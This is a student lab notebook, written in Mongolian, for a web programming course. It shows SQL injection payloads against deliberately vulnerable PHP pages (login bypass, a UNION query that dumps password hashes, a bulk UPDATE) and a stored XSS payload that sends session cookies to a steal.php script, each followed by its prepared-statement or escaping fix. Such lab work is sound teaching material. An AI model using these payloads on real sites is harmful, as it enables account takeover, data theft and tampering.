# Лаборатори 6 — Халдлага ба хамгаалалт (тэмдэглэл)

Бааз: `webprogramming`. Эхлээд phpMyAdmin дээр `employee.sql`-г ажиллуулж
`employee` хүснэгт + 3 хэрэглэгчийг үүсгэнэ.

Бүртгэлтэй хэрэглэгчид:
- admin@test.mn / admin123
- bat@test.mn / bat123
- sara@test.mn / sara123

---

## Алхам 4 — SQL injection-р нэвтрэх (badlogin.php)

`badlogin.php` дээрх SQL:
```
SELECT * FROM employee WHERE email = '$email' AND pass = MD5('$pass')
```

**Халдлага 1 — нэвтрэлт бүрэн тойрох.**
Email талбарт:
```
' OR '1'='1' -- 
```
(төгсгөлд нэг зай). Нууц үг хоосон. Үүсэх query:
```
SELECT * FROM employee WHERE email = '' OR '1'='1' -- ' AND pass = MD5('')
```
`-- ` нь нууц үгийн шалгалтыг тайлбар болгож устгана → эхний хэрэглэгчээр (admin) нэвтэрнэ.

**Халдлага 2 — тодорхой хэрэглэгчээр.**
Email талбарт:
```
admin@test.mn' -- 
```
→ нууц үггүйгээр admin-аар нэвтэрнэ.

---

## Алхам 5 — Хамгаалалт (goodlogin.php)

- `mysqli_prepare` + `mysqli_stmt_bind_param` → оролт SQL болж задрахгүй.
- Баталгаажуулалт-1: талбар хоосон эсэх ("Email хаяг оруулна уу!", "Нууц үг оруулна уу!").
- Баталгаажуулалт-2: и-мэйл regex `^[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}$`
  ("И-мэйл хаяг буруу байна!").
- Клиент (JS `validateLogin`) ба сервер (PHP) хоёр талд шалгана.
- JS идэвхгүй болгосон ч (хөтчийн тохиргоо / `novalidate`) сервер тал барина.

Дээрх injection-ууд goodlogin.php дээр **ажиллахгүй** (бүхэл мөр email гэж үзэгдэнэ).

---

## Алхам 6 — SQL injection-р бүх хэрэглэгчийн мэдээлэл хулгайлах (search.php)

`search.php` дээрх SQL:
```
SELECT name, owner, gender, type, birth FROM pet WHERE name LIKE '%$search%'
```
5 баганатай тул UNION-д мөн 5 багана хэрэгтэй.

Хайх талбарт:
```
' UNION SELECT name, email, pass, 'employee', '' FROM employee -- 
```
Үүсэх query:
```
SELECT ... FROM pet WHERE name LIKE '%' UNION SELECT name, email, pass, 'employee', '' FROM employee -- %'
```
→ хүснэгтэд бүх employee-ийн нэр / и-мэйл / нууц үгийн MD5 хэш харагдана.

**Хамгаалалт — goodsearch.php:** `LIKE ?` prepared statement + гаралтыг `htmlspecialchars`.

---

## Алхам 7 — SQL injection-р баазын мэдээлэл солих (edit.php)

`edit.php` дээрх SQL:
```
UPDATE pet SET name='$name', owner='$owner', type='$type', gender='$gender', birth='$birth' WHERE petid=$petid
```

Засах формын **Name** талбарт:
```
hacked' WHERE 1=1 -- 
```
Үүсэх query:
```
UPDATE pet SET name='hacked' WHERE 1=1 -- ', owner='...' ... WHERE petid=1
```
→ `WHERE 1=1` болон `-- ` нь анхны `WHERE petid=1`-г устгаснаар **бүх** тэжээвэр
амьтны нэрийг 'hacked' болгож өөрчилнө (бөөнөөр нь засварлах халдлага).

**Хамгаалалт — goodedit.php:** prepared statement → ийм query үүсэхгүй.

---

## Алхам 8 — XSS-р нэвтэрсэн хэрэглэгчийн күүки хулгайлах (register.php)

Тэжээвэр амьтан бүртгэх **Name** талбарт:
```
<script>new Image().src='steal.php?c='+document.cookie</script>
```
эсвэл (лабын шаардсанаар window.location ашиглавал):
```
<script>window.location='steal.php?c='+document.cookie</script>
```

- `register.php` оролтыг цэвэрлэхгүй баазад хадгална.
- `list.php` нэрийг цэвэрлэхгүй хэвлэнэ → өөр хэрэглэгч (admin) жагсаалтыг
  үзэхэд script ажиллаж `document.cookie` (PHPSESSID)-г `steal.php` руу илгээнэ.
- `steal.php` түүнийг `stolen.txt`-д бичнэ.

Тэмдэглэл: PHP session күүки анхдагчаар HttpOnly байдаг тул `document.cookie`
уншихгүй. Тиймээс энэ лабд `auth.php`/login дээр `session.cookie_httponly=0`
болгож жишээг ажиллуулав.

**Хулгайлсан күүкийг ашиглах:** `stolen.txt` доторх `PHPSESSID=...`-г өөр
хөтчийн DevTools → Application → Cookies дээр тавиад `list.php` руу орвол
нэвтрэлгүйгээр хохирогчийн session-аар орно.

---

## Алхам 9 — XSS-с хамгаалах (goodregister.php, goodedit.php, goodsearch.php, gooddelete.php)

- Оролт бүрийг `htmlspecialchars(..., ENT_QUOTES, "UTF-8")`-р цэвэрлэж байж баазад хадгална.
- `<script>` тэмдэгтүүд `&lt;script&gt;` болж хувирах тул код болж ажиллахгүй, зүгээр текст болно.
- Мөн бүх query prepared statement-р явна (SQLi-с давхар хамгаална).
- Нэвтрэлт шалгах `isLogin()` хуудас бүрийн толгойд (АЛХАМ 3).
